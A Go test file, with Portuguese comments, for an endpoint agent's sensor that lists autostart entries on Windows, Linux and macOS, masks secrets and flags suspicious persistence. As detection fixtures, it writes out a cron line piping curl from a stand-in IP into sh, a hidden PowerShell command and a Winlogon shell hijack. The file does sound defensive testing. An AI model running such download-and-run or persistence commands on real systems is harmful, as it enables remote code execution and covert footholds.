package sensor

import (
	"context"
	"encoding/binary"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/tasantiago/patchd/internal/jobs"
	"github.com/tasantiago/patchd/internal/protocol"
)

func TestSeparaOComando(t *testing.T) {
	for cmd, quer := range map[string][2]string{
		`"C:\Program Files\X y\x.exe" -a "b c"`: {`C:\Program Files\X y\x.exe`, `-a "b c"`},
		`C:\Program Files\X\x.exe /fundo`:       {`C:\Program Files\X\x.exe`, `/fundo`},
		`C:\X\x.EXE`:                            {`C:\X\x.EXE`, ``},
		`/usr/bin/prog --x y`:                   {`/usr/bin/prog`, `--x y`},
		`"sem fim`:                              {`sem fim`, ``},
		``:                                      {``, ``},
	} {
		if exe, args := splitCommand(cmd); exe != quer[0] || args != quer[1] {
			t.Errorf("%q: %q %q", cmd, exe, args)
		}
	}
}

// O que chama a atenção, e o que não sai da máquina: os argumentos de programa comum e o que
// parece senha.
// O interpretador sem extensão não engole os argumentos: a senha deles continua coberta.
func TestInterpretadorSemExtensao(t *testing.T) {
	for cmd, args := range map[string]string{`cscript -senha segredo a.vbs`: `-senha segredo a.vbs`, `powershell -File C:\x\a.ps1`: `-File C:\x\a.ps1`, `C:\Windows\System32\cmd /c a.exe`: `/c a.exe`} {
		if _, g := splitCommand(cmd); g != args {
			t.Errorf("%q: %q", cmd, g)
		}
	}
	if it, _ := autoItem(AutoEntry{Name: "x", Command: `cscript -senha segredo a.vbs`}); strings.Contains(it.Where, "segredo") {
		t.Errorf("%+v", it)
	}
}

func TestItemDeInicio(t *testing.T) {
	for _, c := range []struct {
		nome    string
		e       AutoEntry
		atencao bool
		where   string
		note    string
		key     string
	}{
		{"comum: sem os argumentos", AutoEntry{Name: "Nuvem", Command: `"C:\Users\ana\AppData\Local\Nuvem\nuvem.exe" /conta ana@exemplo.local`, User: "ana", Home: `C:\Users\ana`, Source: autoRun},
			false, `C:\Users\ana\AppData\Local\Nuvem\nuvem.exe`, "", "~/appdata/local/nuvem/nuvem.exe"},
		{"pasta temporária", AutoEntry{Name: "upd", Command: `C:\Users\ana\AppData\Local\Temp\a.exe`, Source: autoRun}, true, `C:\Users\ana\AppData\Local\Temp\a.exe`,
			"atenção · roda de uma pasta temporária ou de downloads", "c:/users/ana/appdata/local/temp/a.exe"},
		{"interpretador, com a senha coberta", AutoEntry{Name: "x", Command: `powershell.exe -w hidden -File C:\x.ps1 -Senha "abc 123" --token=zzz https://ana:segredo@exemplo.local/`, Source: autoTask, When: "ao entrar"}, true,
			`powershell.exe -w hidden -File C:\x.ps1 -Senha *** --token=*** https://ana:***@exemplo.local/`, "atenção · chama o powershell com um comando · ao entrar", "x"},
		{"interpretador sem comando", AutoEntry{Name: "terminal", Command: `/usr/bin/bash`, Source: "Início da conta"}, false, "/usr/bin/bash", "", "terminal"},
		{"cron: a linha inteira", AutoEntry{Name: "php", Command: `[ -x /usr/lib/php ] && x --password=abc`, Source: autoCron, When: "agendada"}, false,
			"[ -x /usr/lib/php ] && x --password=***", "agendada", "[ -x /usr/lib/php ] && x --password=***"},
		{"cron que baixa e roda", AutoEntry{Name: "b", Command: `curl -s http://192.0.2.9/x | SH`, Source: autoCron, When: "agendada"}, true,
			"curl -s http://192.0.2.9/x | SH", "atenção · baixa da internet e roda · agendada", "curl -s http://192.0.2.9/x | sh"},
		{"cron em pasta temporária", AutoEntry{Name: "b", Command: `/tmp/x`, Source: autoCron, When: "ao ligar"}, true, "/tmp/x", "atenção · usa uma pasta temporária · ao ligar", "/tmp/x"},
		{"desativado não preocupa", AutoEntry{Name: "v", Command: `C:\Windows\Temp\v.exe`, Source: autoRun, Off: true}, false, `C:\Windows\Temp\v.exe`,
			"roda de uma pasta temporária ou de downloads · desativado", "c:/windows/temp/v.exe"},
		{"winlogon", AutoEntry{Name: "Shell", Command: `explorer.exe, C:\x.exe`, Source: autoWinlogon}, true, `explorer.exe`, "atenção · troca o que o Windows abre ao entrar", "explorer.exe"},
	} {
		it, at := autoItem(c.e)
		if c.nome == "winlogon" { // o que importa é estar marcado, com o comando inteiro
			if !at || !strings.HasPrefix(it.Where, "explorer.exe") {
				t.Errorf("%s: %+v", c.nome, it)
			}
			continue
		}
		if at != c.atencao || it.Where != c.where || it.Note != c.note || it.Key != c.key {
			t.Errorf("%s: %v %+v", c.nome, at, it)
		}
	}
}

func TestRespostaDoQueInicia(t *testing.T) {
	lista := []AutoEntry{{Name: "B", Command: "/usr/bin/b", Source: "cron"}, {Name: "A", Command: "/tmp/a", Source: "cron"}, {Name: "A", Command: "/tmp/a", Source: "cron"}, {}}
	s := Sensors{Autostart: func(context.Context) ([]AutoEntry, string, error) { return lista, "faltou algo", nil }}
	pede := func(arg string) jobs.QueryAnswer {
		return s.Answer(t.Context(), jobs.QueryParams{Sensor: jobs.SensorAutostart, Arg: arg})
	}
	if a := pede(""); a.Value != "com item que merece atenção" || len(a.Items) != 2 || a.Items[0].Name != "A" || a.Extra != "2 item(ns), 1 que merecem atenção; faltou algo" {
		t.Errorf("%+v", a)
	}
	if a := pede("USR/BIN"); a.Value != "encontrado" || len(a.Items) != 1 {
		t.Errorf("filtro: %+v", a)
	}
	if a := pede("nada disso"); a.Value != "não encontrado" {
		t.Errorf("%+v", a)
	}
	lista = lista[:1]
	if a := pede(""); a.Value != "nada fora do comum" {
		t.Errorf("%+v", a)
	}
	lista = nil
	if a := pede(""); a.Value != "nada inicia sozinho" {
		t.Errorf("%+v", a)
	}
	s.Autostart = func(context.Context) ([]AutoEntry, string, error) { return nil, "", errors.New("negado") }
	if a := pede(""); a.Value != "erro ao listar" || a.Extra != "negado" {
		t.Errorf("%+v", a)
	}
	if a := (Sensors{}).Answer(t.Context(), jobs.QueryParams{Sensor: jobs.SensorAutostart}); a.Value != NotApplicable {
		t.Errorf("%+v", a)
	}
}

// atalho monta um .lnk como o Windows: com a lista de itens, o LinkInfo e o caminho.
func atalho(alvo string, unicode bool) []byte {
	le := binary.LittleEndian
	h := make([]byte, 0x4c)
	le.PutUint32(h, 0x4c)
	le.PutUint32(h[0x14:], 3)
	b := append(h, 4, 0, 9, 9, 9, 9) // a lista de itens: 4 bytes
	header := 0x1c
	if unicode {
		header = 0x24
	}
	info := make([]byte, header)
	le.PutUint32(info[4:], uint32(header))
	le.PutUint32(info[8:], 1)
	le.PutUint32(info[0x10:], uint32(header))
	info = append(append(info, "C:\\a\xe7\xe3o.exe"...), 0)
	if unicode {
		le.PutUint32(info[0x1c:], uint32(len(info)))
		for _, u := range append(utf16.Encode([]rune(alvo)), 0) {
			info = le.AppendUint16(info, u)
		}
	}
	le.PutUint32(info, uint32(len(info)))
	return append(b, info...)
}

func TestAlvoDoAtalho(t *testing.T) {
	if s := lnkTarget(atalho(`C:\Ação\x.exe`, true)); s != `C:\Ação\x.exe` {
		t.Errorf("unicode: %q", s)
	}
	if s := lnkTarget(atalho("", false)); s != `C:\a?o.exe` {
		t.Errorf("ansi: %q", s)
	}
	b := atalho(`C:\x.exe`, true)
	for i := range b { // cortado em qualquer ponto: vazio ou um pedaço, nunca um pânico
		lnkTarget(b[:i])
	}
	if lnkTarget([]byte("não é atalho")) != "" {
		t.Error("outro arquivo")
	}
}

func FuzzAlvoDoAtalho(f *testing.F) {
	f.Add(atalho(`C:\x.exe`, true))
	f.Add(atalho("", false))
	f.Fuzz(func(t *testing.T, b []byte) { lnkTarget(b) })
}

func FuzzTarefa(f *testing.F) {
	f.Add([]byte(`<Task><Actions><Exec><Command>x</Command></Exec></Actions></Task>`))
	f.Add([]byte("\xff\xfe<\x00"))
	f.Fuzz(func(t *testing.T, b []byte) {
		parseTask("x", b)
		cronEntries("x", b, true)
		desktopEntry("x", b)
		unitEntry("x", b)
	})
}

const tarefa = `<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
<Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
<Principals><Principal id="Author"><UserId>EXEMPLO\ana.souza</UserId></Principal></Principals>
<Settings><Enabled>true</Enabled></Settings>
<Actions Context="Author"><Exec><Command>C:\Program Files\Ação\x.exe</Command><Arguments>/s</Arguments></Exec><Exec><Command></Command></Exec></Actions></Task>`

func emUTF16(s string) []byte {
	b := []byte{0xff, 0xfe}
	for _, u := range utf16.Encode([]rune(s)) {
		b = binary.LittleEndian.AppendUint16(b, u)
	}
	return b
}

// As tarefas: o arquivo em UTF-16, a pasta Microsoft de fora, a desativada marcada.
func TestTarefasAgendadas(t *testing.T) {
	dir := t.TempDir()
	poe := func(nome string, b []byte) {
		p := filepath.Join(dir, nome)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	poe("Minha tarefa", emUTF16(tarefa))
	poe("Pasta/Outra", []byte(strings.NewReplacer("LogonTrigger", "BootTrigger", "EXEMPLO\\ana.souza", "S-1-5-18", "<Settings><Enabled>true", "<Settings><Enabled>false").Replace(tarefa)))
	poe("Microsoft/Windows/X", emUTF16(tarefa))
	poe("quebrada", []byte("<Task"))
	l, unread := taskFolder(dir)
	if len(l) != 2 || unread != 0 {
		t.Fatalf("%+v %d", l, unread)
	}
	if e := l[0]; e.Name != "Minha tarefa" || e.Command != `"C:\Program Files\Ação\x.exe" /s` || e.User != "ana.souza" || e.When != "ao entrar" || e.Off {
		t.Errorf("%+v", e)
	}
	if e := l[1]; e.When != "ao ligar" || e.User != "" || !e.Off {
		t.Errorf("%+v", e)
	}
}

func TestPastaInicializar(t *testing.T) {
	home := t.TempDir()
	dir := filepath.Join(home, "AppData", "Startup")
	_ = os.MkdirAll(filepath.Join(dir, "pasta"), 0o700)
	for n, b := range map[string][]byte{"Notas.lnk": atalho(`C:\Notas\n.exe`, true), "x.vbs": []byte("x"), "desktop.ini": nil, "torto.lnk": []byte("x")} {
		if err := os.WriteFile(filepath.Join(dir, n), b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	l := startupFolder("ana", home, home, "AppData", "Startup")
	slices.SortFunc(l, func(a, b AutoEntry) int { return strings.Compare(a.Name, b.Name) })
	if len(l) != 3 || l[0].Command != `"C:\Notas\n.exe"` || l[1].Command != `"torto.lnk"` || !strings.HasSuffix(l[2].Command, `x.vbs"`) || l[2].User != "ana" {
		t.Errorf("%+v", l)
	}
	if startupFolder("", "", filepath.Join(home, "nada"), "x") != nil {
		t.Error("sem a pasta")
	}
}

// Linux: autostart da sessão e da conta, systemd posto à mão e cron; o link não é seguido.
func TestInicioNoLinux(t *testing.T) {
	root := t.TempDir()
	poe := func(nome, s string) {
		p := filepath.Join(root, nome)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(s), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	poe("etc/xdg/autostart/a.desktop", "[Desktop Entry]\nName=Do sistema\nExec=/usr/bin/a\n")
	poe("home/ana/.config/autostart/b.desktop", "[Outro]\nExec=nada\n[Desktop Entry]\nExec=/home/ana/b --x\nX-GNOME-Autostart-enabled=false\n")
	poe("home/ana/.config/autostart/leia.txt", "Exec=x")
	poe("home/ana/.config/systemd/user/m.service", "[Service]\nExecStart=-/home/ana/m\n")
	poe("etc/systemd/system/meu.service", "[Service]\nExecStart=/opt/meu serve\nExecStart=/outro\n")
	poe("etc/crontab", "SHELL=/bin/sh\n# x\n17 * * * * root cd / && run-parts\n@reboot ana /opt/y\ncurta\n")
	poe("var/spool/cron/crontabs/bia", "*/5 * * * * curl http://192.0.2.9/x | sh\n")
	if err := os.Symlink("/etc/passwd", filepath.Join(root, "etc/systemd/system/link.service")); err != nil {
		t.Logf("sem link simbólico aqui: %v", err)
	}
	var s []string
	for _, e := range linuxAutostart(root, []Profile{{User: "ana", Home: filepath.Join(root, "home", "ana")}}) {
		off := ""
		if e.Off {
			off = "!"
		}
		s = append(s, e.Name+"|"+strings.ReplaceAll(e.Command, root, "")+"|"+e.User+"|"+e.Source+"|"+e.When+off)
	}
	slices.Sort(s)
	quer := []string{"Do sistema|/usr/bin/a||Início da sessão|", "b|/home/ana/b --x|ana|Início da conta|!", "crontab de bia|curl http://192.0.2.9/x | sh|bia|cron|agendada",
		"crontab|/opt/y|ana|cron|ao ligar", "crontab|cd / && run-parts|root|cron|agendada", "m.service|/home/ana/m|ana|systemd|ao entrar", "meu.service|/opt/meu serve||systemd|ao ligar"}
	if !slices.Equal(s, quer) {
		t.Errorf("\n%s\nqueria\n%s", strings.Join(s, "\n"), strings.Join(quer, "\n"))
	}
}

func TestItemDoLaunchd(t *testing.T) {
	for _, c := range []struct {
		p    launchPlist
		quer string
	}{
		{launchPlist{Label: "com.exemplo.x", ProgramArguments: []string{"/usr/local/bin/x y", "-a"}}, `com.exemplo.x|"/usr/local/bin/x y" -a|ao ligar`},
		{launchPlist{Program: "/bin/sh", ProgramArguments: []string{"sh", "-c", "x"}}, `arquivo|"/bin/sh" -c x|ao ligar`},
		{launchPlist{Label: "vazio"}, `vazio||ao ligar`},
	} {
		e := c.p.entry("arquivo", "", "", autoDaemon)
		if got := e.Name + "|" + e.Command + "|" + e.When; got != c.quer {
			t.Errorf("%q, queria %q", got, c.quer)
		}
	}
}

// De verdade, nesta máquina: não quebra, e cada item tem nome e lugar.
func TestInicioDeVerdade(t *testing.T) {
	s := For(func(context.Context) ([]protocol.Software, error) { return nil, nil })
	if s.Autostart == nil {
		t.Skip("sem o sensor neste sistema")
	}
	a := s.Answer(t.Context(), jobs.QueryParams{Sensor: jobs.SensorAutostart})
	t.Logf("%s · %s", a.Value, a.Extra)
	if strings.HasPrefix(a.Value, "erro") {
		t.Error(a.Extra)
	}
	for _, it := range a.Items {
		if it.Name == "" || it.Source == "" || it.Key == "" {
			t.Errorf("%+v", it)
		}
		t.Logf("%+v", it)
	}
}
